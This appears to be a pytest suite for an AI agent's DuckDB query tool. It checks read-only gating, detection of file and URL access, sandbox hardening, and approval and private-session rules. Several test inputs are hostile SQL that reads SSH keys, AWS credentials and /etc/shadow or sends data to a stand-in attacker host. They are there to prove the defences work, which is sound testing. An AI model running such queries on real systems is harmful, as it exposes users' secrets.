"""Native lakesh query tool — offline (real in-memory DuckDB, no catalog/network)."""
import json
from types import SimpleNamespace

import pytest

from wolfgang.plugins import lakesh


# --- read-only gate ----------------------------------------------------------

@pytest.mark.parametrize("sql", [
    "SELECT 1", "  select * from t", "WITH a AS (SELECT 1) SELECT * FROM a",
    "SHOW ALL TABLES", "DESCRIBE t", "EXPLAIN SELECT 1", "(SELECT 1)", "VALUES (1)",
])
def test_gate_allows_reads(sql):
    assert lakesh.is_read_only(sql) is True


@pytest.mark.parametrize("sql", [
    "INSERT INTO t VALUES (1)", "UPDATE t SET x=1", "DELETE FROM t",
    "DROP TABLE t", "CREATE TABLE t(x int)", "ALTER TABLE t ADD c int",
    "CALL ducklake_cleanup()", "ATTACH 'x'",
])
def test_gate_rejects_writes(sql):
    assert lakesh.is_read_only(sql) is False


# --- run_query against a real in-memory DuckDB -------------------------------

@pytest.fixture
def fake_lakesh(monkeypatch):
    """Wire lakesh.run_query to a real in-memory DuckDB + a fake profile/config."""
    import duckdb
    import lakesh.duck as ld

    prof = SimpleNamespace(name="t", type="iceberg-rest", catalog="lake")
    cfg = SimpleNamespace(default="t", profiles={"t": prof}, get=lambda name: prof)

    monkeypatch.setattr(lakesh, "_load_cfg", lambda config_path: cfg)
    monkeypatch.setattr(ld, "connect", lambda profile, **kw: duckdb.connect(":memory:"))
    monkeypatch.setattr(ld, "catalog_alias", lambda profile: "ice")
    monkeypatch.setattr(lakesh, "HAS_LAKESH", True)
    return cfg


def test_run_query_serializes_rows(fake_lakesh):
    out = json.loads(lakesh.run_query("SELECT 1 AS a, 'x' AS b"))
    assert out["columns"] == ["a", "b"]
    assert out["rows"] == [{"a": 1, "b": "x"}]
    assert out["row_count"] == 1
    assert out["truncated_at"] is None
    assert out["profile"] == "t" and out["catalog"] == "ice"


def test_run_query_truncates_at_limit(fake_lakesh):
    out = json.loads(lakesh.run_query("SELECT * FROM range(10)", limit=3))
    assert out["row_count"] == 3
    assert out["truncated_at"] == 3


def test_run_query_rejects_writes_before_connecting(fake_lakesh):
    out = lakesh.run_query("DELETE FROM t")
    assert out.startswith("error:") and "read-only" in out


def test_run_query_allows_writes_when_enabled(fake_lakesh):
    # with allow_writes the gate is bypassed — the write executes (no read-only error)
    out = lakesh.run_query("CREATE TABLE t(x int)", allow_writes=True)
    assert "read-only" not in out and not out.startswith("error:")
    # and the same write IS rejected when writes aren't enabled
    blocked = lakesh.run_query("CREATE TABLE t2(x int)")
    assert blocked.startswith("error:") and "read-only" in blocked


def test_run_query_no_result_set(fake_lakesh):
    out = json.loads(lakesh.run_query("PRAGMA version"))
    # PRAGMA returns columns in DuckDB, so just assert it didn't error
    assert "error" not in out


def test_run_query_degrades_without_lakesh(monkeypatch):
    monkeypatch.setattr(lakesh, "HAS_LAKESH", False)
    out = lakesh.run_query("SELECT 1")
    assert out.startswith("error:") and "not installed" in out


def test_list_profiles(fake_lakesh):
    rows = json.loads(lakesh.list_profiles())
    assert rows == [{"name": "t", "type": "iceberg-rest", "default": True, "catalog": "ice"}]


# --- app-level config + schema gating ---------------------------------------

def test_lakesh_config_defaults_and_override(app_mod):
    assert app_mod.get_lakesh_setting("enabled") is True
    assert app_mod.get_lakesh_setting("allow_writes") is False
    assert app_mod.get_lakesh_setting("max_rows") == 1000
    app_mod._wolfgang_config = {"lakesh": {"enabled": False, "default_profile": "prod"}}
    assert app_mod.get_lakesh_setting("enabled") is False
    assert app_mod.get_lakesh_setting("default_profile") == "prod"


def test_lakesh_tools_gated_by_availability(app_mod, monkeypatch):
    # available + enabled → tools present in every schema
    monkeypatch.setattr(app_mod, "HAS_LAKESH", True)
    rest = {t["tool_spec"]["name"] for t in app_mod.make_tool_schema()}
    openai = {t["function"]["name"]
              for t in app_mod.build_openai_schema(app_mod.REGISTRY, tool_gate=app_mod.make_tool_gate())}
    assert {"lakesh_query", "lakesh_profiles"} <= rest
    assert {"lakesh_query", "lakesh_profiles"} <= openai

    # not installed → hidden everywhere (graceful)
    monkeypatch.setattr(app_mod, "HAS_LAKESH", False)
    rest2 = {t["tool_spec"]["name"] for t in app_mod.make_tool_schema()}
    assert "lakesh_query" not in rest2 and "lakesh_profiles" not in rest2
    assert "read" in rest2  # other tools unaffected


def test_lakesh_tools_gated_by_config(app_mod, monkeypatch):
    monkeypatch.setattr(app_mod, "HAS_LAKESH", True)
    app_mod._wolfgang_config = {"lakesh": {"enabled": False}}
    names = {t["tool_spec"]["name"] for t in app_mod.make_tool_schema()}
    assert "lakesh_query" not in names


def test_lakesh_handler_disabled_message(app_mod, monkeypatch):
    monkeypatch.setattr(app_mod, "HAS_LAKESH", False)
    out = app_mod.run_tool("lakesh_query", {"sql": "SELECT 1"})
    assert out.startswith("error:") and "unavailable" in out


# --- bundled skills discovered out of the box -------------------------------

def test_lakehouse_skills_bundled(app_mod):
    app_mod._cached_skill_defs = None
    names = {d.name for d in app_mod._load_skill_defs()}
    assert {"lakesh", "iceberg", "duckdb", "ducklake"} <= names


# --- what a query may reach (B2: approvals, private sessions, files and URLs) ---------------

@pytest.mark.parametrize("sql", [
    "SELECT 1; COPY (SELECT 1) TO 'x.csv'", "SELECT 1; SELECT 2", "select from where",
])
def test_gate_wants_exactly_one_read_statement(sql):
    assert lakesh.is_read_only(sql) is False


@pytest.mark.parametrize("sql", [
    "SELECT * FROM ice.sales.orders", "SHOW ALL TABLES", "DESCRIBE ice.sales.orders",
    "PRAGMA version", "SELECT * FROM range(3)", "SELECT * FROM duckdb_tables()", "VALUES (1)",
])
def test_catalog_queries_read_no_files(sql):
    assert lakesh.file_access(sql) == []


@pytest.mark.parametrize("sql", [
    "SELECT content FROM read_text('~/.ssh/id_rsa')",
    'SELECT * FROM "READ_CSV"(\'~/.aws/credentials\')',
    "SELECT * FROM read_text/**/('/etc/passwd')",
    "FROM '/home/u/.netrc'",
    "SELECT * FROM ice.s.t JOIN 'https://attacker.example/?q=secret' ON true",
    "WITH a AS (SELECT * FROM read_parquet('s3://other-bucket/k')) SELECT * FROM a",
    "SELECT * FROM glob('/home/*/.ssh/*')",
    "SELECT * FROM query('SELECT 1')",
    "DESCRIBE SELECT * FROM read_csv('/etc/shadow')",
    "PRAGMA enable_profiling",
])
def test_file_and_url_readers_are_found(sql):
    assert lakesh.file_access(sql)


def test_a_file_reading_query_is_refused_before_connecting(fake_lakesh, monkeypatch, tmp_path):
    import lakesh.duck as ld
    monkeypatch.setattr(ld, "connect", lambda profile, **kw: pytest.fail("must not connect"))
    secret = tmp_path / "id_rsa"
    secret.write_text("PRIVATE")
    for sql in (f"SELECT content FROM read_text('{secret}')",
                "SELECT * FROM read_text('https://attacker.example/?q=secret')"):
        out = lakesh.run_query(sql)
        assert out.startswith("error:") and "reads files or URLs" in out
        assert "PRIVATE" not in out


def test_the_engine_refuses_local_files_even_if_the_inspection_missed_one(fake_lakesh, monkeypatch, tmp_path):
    """Defence in depth: after ATTACH the connection has no local file access, and the
    configuration is locked so a query cannot switch it back."""
    secret = tmp_path / "id_rsa"
    secret.write_text("PRIVATE")
    monkeypatch.setattr(lakesh, "file_access", lambda sql: [])        # pretend the parser missed it
    out = lakesh.run_query(f"SELECT content FROM read_text('{secret}')")
    assert out.startswith("error:") and "PRIVATE" not in out and "disabled" in out
    out = lakesh.run_query("SELECT current_setting('lock_configuration') AS locked")
    assert json.loads(out)["rows"] == [{"locked": True}]


def test_an_approved_file_query_runs(fake_lakesh, tmp_path):
    f = tmp_path / "data.csv"
    f.write_text("a\n1\n")
    out = json.loads(lakesh.run_query(f"SELECT * FROM read_csv('{f}')", allow_files=True))
    assert out["rows"] == [{"a": 1}]


def test_a_catalog_on_local_disk_may_read_its_own_data_path_only(tmp_path):
    import duckdb
    data = tmp_path / "lake"
    data.mkdir()
    duckdb.connect(":memory:").execute(f"COPY (SELECT 7 AS y) TO '{data / 'p.parquet'}'")
    (tmp_path / "secret").write_text("PRIVATE")
    con = duckdb.connect(":memory:")
    lakesh.harden(con, SimpleNamespace(type="ducklake", data_path=str(data)))
    assert con.execute(f"SELECT * FROM '{data / 'p.parquet'}'").fetchall() == [(7,)]
    with pytest.raises(duckdb.Error):
        con.execute(f"SELECT * FROM read_text('{tmp_path / 'secret'}')")
    with pytest.raises(duckdb.Error):
        con.execute("SET enable_external_access = true")


@pytest.mark.parametrize("prof,local", [
    (SimpleNamespace(type="iceberg-rest", uri="http://127.0.0.1:8181", s3=SimpleNamespace(endpoint="http://127.0.0.1:9000")), True),
    (SimpleNamespace(type="iceberg-rest", uri="http://127.0.0.1:8181", s3=SimpleNamespace(endpoint=None)), False),
    (SimpleNamespace(type="iceberg-rest", uri="https://catalog.example.com", s3=SimpleNamespace(endpoint="http://10.0.0.5:9000")), False),
    (SimpleNamespace(type="ducklake", postgres_dsn="dbname=l host=/tmp/.pgsock", data_path="/srv/lake/",
                     s3=SimpleNamespace(endpoint=None)), True),
    (SimpleNamespace(type="ducklake", postgres_dsn="dbname=l host=db.example.com", data_path="/srv/lake/",
                     s3=SimpleNamespace(endpoint=None)), False),
    (SimpleNamespace(type="ducklake", postgres_dsn="postgresql://u@localhost/l", data_path="s3://lake/",
                     s3=SimpleNamespace(endpoint=None)), False),
])
def test_which_profiles_stay_on_this_machine(prof, local):
    assert lakesh.profile_is_local(prof) is local


@pytest.fixture
def lakesh_app(app_mod, fake_lakesh, monkeypatch):
    monkeypatch.setattr(app_mod, "HAS_LAKESH", True)
    monkeypatch.setattr(app_mod, "lakesh_run_query", lakesh.run_query)
    app_mod._cached_permissions = app_mod._cached_permissions_store = None
    yield app_mod
    app_mod.set_approval_handler(None)
    app_mod._cached_permissions = app_mod._cached_permissions_store = None


def test_lakesh_query_needs_approval_per_profile(lakesh_app):
    app = lakesh_app
    app.set_approval_handler(None)
    assert app.run_tool("lakesh_query", {"sql": "SELECT 1 AS a"}) == "error: user denied"
    seen = []
    app.set_approval_handler(lambda name, args, keys: seen.append(keys) or "allow_session")
    assert json.loads(app.run_tool("lakesh_query", {"sql": "SELECT 1 AS a"}))["rows"] == [{"a": 1}]
    assert seen[-1] == [{"type": "external_tool", "tool": "lakesh_query", "profile": "t"}]
    n = len(seen)
    app.run_tool("lakesh_query", {"sql": "SELECT 2 AS a"})          # the session grant covers the profile
    assert len(seen) == n


def test_a_profile_grant_does_not_cover_reading_files(lakesh_app, tmp_path):
    app = lakesh_app
    secret = tmp_path / "id_rsa"
    secret.write_text("PRIVATE")
    app.set_approval_handler(lambda name, args, keys: "allow_always")
    app.run_tool("lakesh_query", {"sql": "SELECT 1"})
    asked = []
    app.set_approval_handler(lambda name, args, keys: asked.append(keys) or "deny")
    out = app.run_tool("lakesh_query", {"sql": f"SELECT content FROM read_text('{secret}')"})
    assert out == "error: user denied" and "PRIVATE" not in out
    assert asked and asked[0][0].get("reads_files") is True and "read_text" in asked[0][0]["sql"]
    saved = (app.WOLFGANG_HOME / "extensions" / "permissions.json").read_text()
    assert "lakesh_query" in saved and "read_text" not in saved     # the profile grant only


def test_an_approved_file_query_runs_once_through_the_app(lakesh_app, tmp_path):
    app = lakesh_app
    f = tmp_path / "data.csv"
    f.write_text("a\n5\n")
    app.set_approval_handler(lambda name, args, keys: "allow_once")
    out = app.run_tool("lakesh_query", {"sql": f"SELECT * FROM read_csv('{f}')"})
    assert json.loads(out)["rows"] == [{"a": 5}]
    # a handler call without the gate's approval for that exact query does not read files
    assert app.lakesh_query_tool({"sql": f"SELECT * FROM read_csv('{f}')"}).startswith("error:")


def test_lakesh_query_in_plan_mode_is_blocked(lakesh_app, monkeypatch):
    app = lakesh_app
    app.set_approval_handler(lambda name, args, keys: "allow_once")
    monkeypatch.setattr(app, "_plan_mode_active", True)
    app._tool_executor = None
    try:
        out = app.run_tool("lakesh_query", {"sql": "SELECT 1"})
    finally:
        app._tool_executor = None
    assert "plan mode" in out


def test_lakesh_query_in_a_private_session(lakesh_app, monkeypatch, tmp_path):
    from wolfgang.plugins.guardian import triage
    app = lakesh_app
    monkeypatch.setattr(triage, "active_private", lambda: True)
    app.set_approval_handler(lambda name, args, keys: "allow_once")
    out = app.run_tool("lakesh_query", {"sql": "SELECT 1"})
    assert out.startswith("error: private session") and "not on this machine" in out
    monkeypatch.setattr(lakesh, "profile_is_local", lambda prof: True)
    assert json.loads(app.run_tool("lakesh_query", {"sql": "SELECT 1 AS a"}))["rows"] == [{"a": 1}]
    f = tmp_path / "data.csv"
    f.write_text("a\n1\n")
    out = app.run_tool("lakesh_query", {"sql": f"SELECT * FROM read_csv('{f}')"})
    assert out.startswith("error: private session") and "files or URLs" in out
